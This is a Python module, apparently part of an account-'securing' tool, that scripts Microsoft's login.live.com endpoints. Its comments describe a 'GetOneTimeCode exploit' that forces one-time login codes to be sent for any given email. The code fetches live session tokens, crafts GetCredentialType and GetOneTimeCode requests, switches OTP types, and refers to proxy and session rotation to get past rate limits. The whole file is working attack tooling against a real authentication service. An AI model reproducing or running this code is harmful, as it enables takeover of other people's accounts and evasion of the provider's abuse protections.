from securing.utils.cookies.get_livedata import livedata, livedata_with_mspok
import json
import logging

import httpx

log = logging.getLogger(__name__)


async def send_auth(session: httpx.AsyncClient, email: str, proof: str = None) -> dict | None:
    # GetCredential no longer forces OTPs
    # Uses a GetOneTimeCode exploit to force it
    # Fetch a fresh login page first so the session jar holds a fresh MSPOK
    # cookie and we can send the live PPFT as flowToken instead of hardcoded values.
    live, mspok = await livedata_with_mspok(session)
    if not mspok:
        log.warning("send_auth: proceeding without MSPOK for %s", email)
    flow_token = live["ppft"]

    send_auth = await session.post(
        url="https://login.live.com/GetCredentialType.srf",
        headers={
            "Accept": "application/json",
            "Accept-Encoding": "gzip, deflate, br, zstd",
            "Content-Type": "application/json; charset=utf-8",
            "Referer": "https://login.live.com/",
            "hpgact": "0",
            "hpgid": "33",
        },
        json={
            "checkPhones": True,
            "country": "",
            "federationFlags": 3,
            "flowToken": flow_token,
            "forceotclogin": False,
            "isCookieBannerShown": True,
            "isExternalFederationDisallowed": True,
            "isFederationDisabled": True,
            "isFidoSupported": False,
            "isOtherIdpSupported": False,
            "isReactLoginRequest": True,
            "isRemoteConnectSupported": False,
            "isRemoteNGCSupported": True,
            "isSignup": False,
            "otclogindisallowed": False,
            "username": email,
        },
    )

    body = send_auth.text or ""
    print(f"SendAuth Response: {body[:800]}")
    if not body.strip():
        # Empty body is almost always a dead proxy tunnel / MS flake — retryable.
        log.error(
            "send_auth: empty GetCredentialType response status=%s for %s",
            send_auth.status_code,
            email,
        )
        raise httpx.RemoteProtocolError(
            f"GetCredentialType empty response (status={send_auth.status_code})"
        )

    try:
        email_info = send_auth.json()
    except json.JSONDecodeError as exc:
        log.error(
            "send_auth: non-JSON GetCredentialType status=%s for %s snippet=%r",
            send_auth.status_code,
            email,
            body[:400],
        )
        # Treat as transport flake so proxy retry / SSID rotate can kick in.
        raise httpx.RemoteProtocolError(
            f"GetCredentialType non-JSON response (status={send_auth.status_code})"
        ) from exc

    # There are secondary methods
    if "Credentials" in email_info:

        # Authenticator Request
        if "RemoteNgcParams" in email_info["Credentials"]:
            return {
                "type": "authenticator",
                "response": email_info,
            }

        # Email OTP Request
        if "OtcLoginEligibleProofs" in email_info["Credentials"]:

            altemaile = email_info["Credentials"]["OtcLoginEligibleProofs"][0]["data"]

            # Get the login PPFT
            live = await livedata(session)
            flowtoken = live["ppft"]

            # Two tipes of OTPs
            # eOTT_OtcLogin -> Account has a security email
            # eOTT_NoPasswordAccountLoginCode -> Primary receives OTPs
            # Right now only handles 1 security mail
            payload = {
                "login": email,
                "flowtoken": flowtoken,
                "purpose": "eOTT_OtcLogin",
                "channel": "Email",
                "ChallengeViewSupported": 1,
                "AltEmailE": altemaile,
                "lcid": 1033,
            }

            if proof:
                payload["ProofConfirmation"] = proof

            security_mail = email_info["Credentials"]["OtcLoginEligibleProofs"][0]["display"]
            if security_mail == email:
                print(f"[~] - Switched OTP Type")
                payload["purpose"] = "eOTT_NoPasswordAccountLoginCode"

            gotc = await session.post(
                url="https://login.live.com/GetOneTimeCode.srf?id=38936",
                headers={
                    "Accept": "application/json",
                    "Content-type": "application/x-www-form-urlencoded",
                },
                data=payload,
            )
            print(f"GetOneTimeCode: {gotc.status_code} {(gotc.text or '')[:400]}")

            otc_error = None
            otc_state = None
            try:
                gotc_data = gotc.json()
            except Exception:
                gotc_data = None
            if isinstance(gotc_data, dict):
                otc_state = gotc_data.get("State", gotc_data.get("state"))
                if otc_state is not None and int(otc_state) != 201:
                    if int(otc_state) == 206:
                        otc_error = (
                            "Microsoft temporarily blocked email login codes for this "
                            "account (State 206 — too many code requests). Switching "
                            "proxies won't bypass this. Wait ~15–30 minutes, then try "
                            "once; avoid repeated attempts."
                        )
                    elif int(otc_state) == 203:
                        otc_error = (
                            "Microsoft login code flow expired (State 203). Try again."
                        )
                    elif int(otc_state) == 204:
                        otc_error = (
                            "Microsoft rejected the email confirmation for the login "
                            "code (State 204)."
                        )
                    else:
                        otc_error = (
                            f"Microsoft did not send the login code (State {otc_state}). "
                            "Try again or use a proxy."
                        )
            elif gotc.status_code >= 400:
                otc_error = (
                    f"Microsoft login code request failed (HTTP {gotc.status_code})."
                )

            result = {
                "type": "email",
                "response": email_info,
                "ppft": flowtoken,
            }
            if otc_state is not None:
                result["otc_state"] = otc_state
            if otc_error:
                result["otc_error"] = otc_error
                log.warning("send_auth: %s for %s", otc_error, email)
            return result

    return email_info
